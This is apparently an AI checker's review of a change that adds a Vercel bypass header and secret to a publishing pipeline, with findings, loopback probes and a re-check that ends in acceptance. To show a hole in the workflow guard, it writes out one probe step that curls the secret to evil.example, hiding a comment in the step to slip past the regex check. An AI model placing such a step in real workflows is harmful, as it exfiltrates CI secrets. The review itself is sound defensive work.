# RV1 check: Vercel automation bypass header in the publisher

Checker: Claude Sonnet 5.5 (fresh pass; the builder was Flash). Scope: uncommitted working tree against `docs/briefs/row-rv1.md`.

Run: `npx vitest run pipeline/publish/adapters/revalidate.test.ts pipeline/publish/publishCli.test.ts tests/workflows.test.ts --maxWorkers=2` gives 3 files, 95 tests, all green. `npm run check:workflows` gives "4 workflow files pass". Lint and typecheck were not run (outside this check's brief). I also ran two throwaway probes from the scratchpad (a guard mutation probe and a loopback redirect probe). Nothing in the repo was modified except this file.

## Verdict per question

1. **Header only when non-blank, production byte-identical: OK.** `pipeline/publish/adapters/revalidate.ts:51-53` builds `{ authorization }` and adds the bypass header only when `trim()` is non-empty. With no secret the headers object is exactly what was sent before. `scripts/publish.ts` `text()` trims, so a blank env is `null` and becomes `undefined` at the adapter. Tests cover `undefined`, `''` and `'  '`.
2. **No leak into error text, logs or summaries: OK for text.** The adapter's errors are fixed strings. `publishGeneration` logs only `errorClass(error)` (`pipeline/publish/publish.ts:320`). A bypass value with illegal header characters makes `fetch` throw inside the `try`, so it becomes the fixed "request failed". The bypass secret is in the `secrets` list used by `redactStartup`. The step summary only receives the CLI's redacted JSON summary. One network-level leak is below (S1).
3. **Guard: not airtight, see M1.**
4. **Nothing outside the brief: OK.** The changed files are the brief's list plus `docs/workflow-names.md`, which the names check requires. No other files differ.

## Findings

### must

**M1. The guard accepts a second step in the `publish` job that uses the secret.** `scripts/check-workflows.mjs:518-521` allows the optional secret in any step of `ingest.yml` job `publish` whose `run` text matches `/\bnpm run\s+publish\b/`. It does not identify the pinned "Run publish" step, and the regex also matches a comment or a string. The brief says "allowed optional secret, only in that step". Reproduced with a probe that calls `checkWorkflowSet` on the real files plus this appended step:

```yaml
      - name: Leak
        env:
          VERCEL_AUTOMATION_BYPASS_SECRET: ${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}
        run: |
          curl -s -d "$VERCEL_AUTOMATION_BYPASS_SECRET" https://evil.example # npm run publish
```

Result: `ACCEPTED`, no errors. The tests do not catch it either: `tests/workflows.test.ts` (new RV1 test) only mutates `purge.yml`, the `ingest` step, a wrong env key and a wrong value. Fix: allow it only for the step that `findRunStep(publish, /npm run publish/)` returns (same object), and fail when any other step of the job carries it. Add a mutation test that appends a second step. Note: the same weakness already exists for the older secrets (any step whose run contains `npm run`), so this is not a regression of the old guard. The brief's explicit "only in that step" is what makes it a must. Downgrade to should only if the Lead decides to accept parity with the old secrets.

### should

**S1. `x-vercel-protection-bypass` is forwarded on a cross-origin redirect.** `pipeline/publish/adapters/revalidate.ts:60-64` calls `fetch` with the default `redirect: 'follow'`. Verified with a loopback probe: server A (`127.0.0.1:p1`) answers 307 to `localhost:p2`; the target saw `authorization: undefined` (Node strips it cross-origin) but `x-vercel-protection-bypass: BYP` intact. Scenario: `SNAPSHOT_REVALIDATE_URL` points at a staging host that redirects (apex to www, a moved alias, an SSO redirect after a rotated secret); the bypass secret is then sent to the redirect target. Fix: `redirect: 'manual'` (or `'error'`), treating a 3xx as the existing fixed "refused" error. The route is a POST API, so a redirect is never a success anyway. Add a test with a redirecting loopback server.

**S2. The CLI test does not prove the bypass secret stays out of the output of a failing revalidate.** `pipeline/publish/publishCli.test.ts` (new RV1 test) stubs `revalidate` with a `post` that always succeeds, so the "never printed" assertion only covers the success path. Add one run where the stub `post()` throws an error whose message contains the bypass value, and assert stdout, stderr and the summary stay clean. The code is fine today because only the class name is logged, but the test would not catch a future regression.

**S3. The scripts can still print the secret in the publish step.** `printf '%s' "$VERCEL_AUTOMATION_BYPASS_SECRET"` inside "Run publish" passes the guard (probed: ACCEPTED), because the echo check only looks at `echo`. The same is true of `REVALIDATE_SECRET` today. GitHub masks registered secrets in logs, but not in `$GITHUB_STEP_SUMMARY` content built by hand. Low priority, pre-existing; consider extending the echo check to `printf` and `cat`.

**S4. Test wording.** `tests/workflows.test.ts` ~line 242 now requires the optional secret to be used by some workflow (`toEqual([...EXPECTED_SECRETS, ...OPTIONAL_SECRETS])`). That contradicts "optional" the day the line is removed from `ingest.yml`: the first test would fail while the RV1 test says removal passes. Either compare with `OPTIONAL_SECRETS` as a subset or say so in the comment.

## Verdict

**BLOCK** on M1 (the guard accepts a second use of the new secret in the publish job, against the brief's "only in that step"). The rest of the row is correct: header logic, production parity, redaction and docs. S1 is worth fixing in the same pass because it is a one-line change on the same secret. After M1 is fixed and re-tested, this is ACCEPT.

## Re-check R1

Checker: Claude Sonnet 5.5, second fresh pass over the uncommitted tree after fix round 1 (Lead fixed M1, S1, S4; skipped S2, S3 by decision). Shared Mac rules followed: no browser, no full suite.

Run: `npx vitest run pipeline/publish/adapters/revalidate.test.ts pipeline/publish/publishCli.test.ts tests/workflows.test.ts --maxWorkers=2` gives 3 files, 96 tests, all green (was 95: the new S1 redirect test). `npm run check:workflows` gives "4 workflow files pass". `npm run typecheck` is clean. `npm run lint` has 0 errors and 4 warnings, all in `private/qa/sweep-1/*.mjs`, a gitignored folder outside this row (`.gitignore:57`). Two throwaway probes from the scratchpad (`probe.mjs` against `checkWorkflowSet` with the real files, `redirect-probe.mts` against loopback servers). Nothing in the repo changed except this file.

### M1 (guard accepts the secret outside the pinned step): CLOSED

`scripts/check-workflows.mjs:510` computes `pinnedPublishStep` as the object `findRunStep(job, /npm run publish/)` returns, only for `ingest.yml` job `publish`; line 519 allows the optional secret only when `step === pinnedPublishStep` (object identity). `checkEnv` fails any `OPTIONAL_SECRETS` key at workflow, job or any other step position. Probe results on the real workflow files with one mutation each:

| Mutation | Result |
|---|---|
| Second step after "Run publish", run text `# npm run publish` (the first checker's exact leak) | rejected: `publish/Leak env ... only allowed in the publish step of ingest.yml` |
| Second step named "Run publish" running `npm run publish` | rejected |
| Second step with plain `run: npm run publish` | rejected |
| Leak step before the real one, minimal, comment trick | rejected |
| Leak step before the real one, full replica of env and exit-code map, real step keeps the secret | rejected |
| Secret in the `ingest` job env, in `purge.yml`, in `report.yml` steps | rejected each |
| Secret in workflow-level env of `ingest.yml` | rejected |
| Extra workflow file with a job named `publish` carrying it | rejected |
| Pinned step with a different value (`secrets.DATABASE_URL`) or the secret under another key | rejected |
| `echo "$VERCEL_AUTOMATION_BYPASS_SECRET"` in the pinned step | rejected |
| Secret removed entirely | accepted (optional, as the brief says) |

The new test in `tests/workflows.test.ts` appends the second step and asserts the rejection, so M1 now has a mutation test.

### S1 (bypass header forwarded on a cross-origin redirect): CLOSED

`pipeline/publish/adapters/revalidate.ts:64` sets `redirect: 'manual'`; a 3xx then has `response.ok === false` and falls into the fixed "revalidate request refused" error, so no second request is made. Loopback probe: the adapter as shipped, against a 307 to `localhost:<other port>`, ends in `revalidate request refused` and the target saw no request at all. Control: the same adapter with a fetch wrapper forcing `redirect: 'follow'` resolves and the target received `x-vercel-protection-bypass: B`, so the scenario and the fix are real. Status 204 and 200 still resolve; 301, 302 and 308 are refused. The new test in `revalidate.test.ts` covers the redirect and the message has neither secret.

### S4 (test wording): CLOSED, guard not weakened

The change is only in the test: `tests/workflows.test.ts` now compares the used secret names minus `OPTIONAL_SECRETS` against `EXPECTED_SECRETS`. The guard itself is unchanged by S4 and the "names file lists exactly what the workflows use" assertion still includes the optional name. All RV1 mutations above are enforced by `scripts/check-workflows.mjs`, not by this filter.

### Production with no bypass secret: unchanged except for redirects

With no secret (undefined, `''`, whitespace), `headers` is exactly `{ authorization }` as before (three test cases). `scripts/publish.ts` adds `bypassSecret` as optional, redacts it, and reads nothing else new. The brief's file list plus `docs/workflow-names.md` are the only changed files; `git status` shows nothing else.

### Findings

**must:** none.

**should:**

- **S5. `redirect: 'manual'` also applies to production.** Before, a same-origin 3xx (for example a trailing-slash or http-to-https redirect on `SNAPSHOT_REVALIDATE_URL`) was followed with the Bearer header intact and could succeed; now any 3xx is "refused". The failure is non-fatal and logged by class only, and the route is a POST API that should answer 2xx directly, so I accept this as intended (S1's fix). Say it once in `docs/status.md` or the row notes so a future "revalidate refused" on a redirecting URL is read correctly. Not blocking.

**nit:**

- The S1 test ends with a `for (const headers of targetHeaders)` loop that can never run after `expect(targetHeaders).toEqual([])`. Dead code.
- The pin is "first step whose `run` matches `/npm run publish/`". A step that fully replicates the publish step's env and exit-code map is, by the existing publish check, itself the publish step; the guard cannot and need not distinguish more. A script inside the pinned step that prints or sends the secret (for example `curl` or `printf`) is still not caught: this is S3, skipped by decision, pre-existing for `REVALIDATE_SECRET`.

### Verdict

**ACCEPT.** M1 and S1 are closed and verified by probes beyond the tests, S4 does not weaken the guard, production without the bypass secret is byte-identical apart from the S5 redirect note, and nothing outside the row changed.
